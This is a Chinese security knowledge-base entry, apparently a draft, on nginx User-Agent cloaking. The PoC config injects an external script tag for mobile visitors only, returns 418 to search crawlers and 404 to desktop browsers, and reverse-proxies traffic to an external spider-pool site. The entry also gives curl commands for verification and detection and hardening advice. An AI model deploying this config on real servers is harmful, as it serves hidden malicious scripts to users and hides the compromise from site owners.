---
id: web-generic-nginx-ua-cloaking-mobile-script-inject-spider-pool-proxy
title: nginx 按 User-Agent 三路分流挂马：爬虫 418、移动端 200 注入外链脚本、其余 404，@ck_hijack 反代到蜘蛛池
type: scenario
domain: web
path: web/generic
technique: nginx-ua-cloaking-mobile-inject-spider-pool
tags:
- web
- nginx
- cloaking
- user-agent
- defacement
- spider-pool
- seo-hijack
cve: []
severity: medium
confidence: medium
status: draft
created: '2026-12-25'
updated: '2026-12-25'
url: /docs/web/generic/web-generic-nginx-ua-cloaking-mobile-script-inject-spider-pool-proxy/
draft: false
kb_aliases:
- nginx UA 分流挂马
- Baiduspider 418
- 移动端注入 script
- 蜘蛛池反代
- ck_hijack
- UA cloaking 挂马
---

## 一句话结论

拿到 nginx 配置写权限后，在挂马路径 `location ~* ^/(papa|details|finance)/` 用 `$http_user_agent` 分流：搜索引擎爬虫（Baiduspider/bingbot）返回 418，移动端 UA（Android|iPhone|iPad|iPod|Mobile|Windows Phone）返回 200 并注入 `<script src="http://...">` 外链脚本，其他 UA 返回 404；另用 `location @ck_hijack` 把流量 `proxy_pass` 到外部站点并伪造 X-Real-IP / X-Forwarded-For（蜘蛛池/流量代理）。

## 原理

- UA 分流（cloaking）：普通用户（尤其移动端）看到挂马脚本，搜索引擎爬虫看到 418（不索引、不暴露），站长用桌面浏览器自查看到 404 正常页——三路响应互不相同，隐藏挂马。
- 实测对照：移动端 200（注入脚本标签，78 字节）；桌面 Chrome 404（标准 404 页，146 字节）；Baiduspider 418（8 条外链）。
- 流量来自真实用户：日志里仅这三个路径就有 9,278 次访问，来源是移动终端，Referer 全部指向搜索引擎。
- 蜘蛛池反代：`location @ck_hijack { proxy_pass https://<外部站>; proxy_set_header Host <...>; proxy_set_header X-Real-IP $remote_addr; proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for; proxy_ssl_server_name on; proxy_ssl_name <...>; }`——把命中的流量转到外部站点，并带上真实来源 IP 头。
- 物证：nginx 配置（`$http_user_agent` 条件 return/proxy_pass）本身；用 `curl -A` 三种 UA 对比状态码与响应体即可复现。

## 触发条件

- 攻击者已获得 nginx 配置写权限（Web 后台、WebShell 或配置管理接口）。
- 站点由 nginx 承载（location 正则与 UA 条件可用）。

## 利用步骤

1. 在 nginx 配置加挂马 location（正则匹配若干路径）与 UA 条件：
   - 爬虫 UA → `return 418`；
   - 移动端 UA → `add_header Content-Type "text/html; charset=UTF-8"` + `return 200 '<script src="http://<挂马域>/x.js"></script>'`；
   - 其他 → `return 404`。
2. 加 `location @ck_hijack` 反代到外部蜘蛛池站（proxy_pass + Host/X-Real-IP/X-Forwarded-For + proxy_ssl_server_name）。
3. 用 `curl -A` 三种 UA 验证分流结果。
4. 观察访问日志（移动端 UA、Referer 来自搜索引擎的流量）。

## PoC

```nginx
location ~* ^/(papa|details|finance)/ {
    # 爬虫：418
    if ($http_user_agent ~* "(Baiduspider|baiduspider|bingbot)") {
        return 418;
    }
    # 移动端：返回注入脚本
    if ($http_user_agent ~* "(Android|iPhone|iPad|iPod|Mobile|Windows Phone)") {
        add_header Content-Type "text/html; charset=UTF-8";
        return 200 '<script src="http://cdn.example/la.js"></script>';
    }
    # 其他（PC）: 404
    return 404;
}

location @ck_hijack {
    proxy_pass https://<external-site>;
    proxy_set_header Host <external-host>;
    proxy_set_header X-Real-IP $remote_addr;
    proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
    proxy_ssl_server_name on;
    proxy_ssl_name <external-host>;
}
```

```bash
# 三种 UA 分别取响应体与状态码
for ua in "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) Mobile" \
          "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0" \
          "Baiduspider"; do
  echo "=== $ua"
  curl -s -o /tmp/body -w '%{http_code} %{size_download}\n' -A "$ua" https://www.example.com/
  head -c 200 /tmp/body; echo
done
```

## 变体与关联

- 变体：按 Referer / GeoIP / Cookie 分流；爬虫 UA 返回正常页而非 418；`return 200` 直接输出脚本 vs `add_header` 改写；反代到博彩/色情/挖矿页。
- 关联：[[defense-incident-response-web-defacement-proxy-js-ua-redirect-triage]]（防御侧：Burp Repeater 停跳转读源码，发现 1.js 按 UA 分流）、[[defense-incident-response-virtualhost-seo-cache-db-dual-write-triage]]（SEO 劫持的 UA 分流 JS + 缓存/数据库双写）、[[web-generic-site-hijack-hidden-iframe-js-cryptomining]]（主页挂马隐藏 iframe 挖矿）。
- 边界：只改 nginx 配置时，`curl` 直连源站即可绕过分流看到真实响应；CDN/缓存层可能掩盖。

## 检测与防御

- 排查：读 nginx 配置找 `$http_user_agent` 条件、`return 418`、`proxy_pass` 到外部站点的 location；`nginx -T` 导出全量配置比对。
- 复现：`curl -A` 移动端/桌面/爬虫三种 UA 对比状态码与响应体大小。
- 日志：移动端 UA + Referer 为搜索引擎的异常访问量；同一路径三种响应。
- 加固：nginx 配置变更纳入审计与文件完整性监控；Web 目录/配置禁止 Web 进程写入；用 `nginx -T` 定期基线比对。
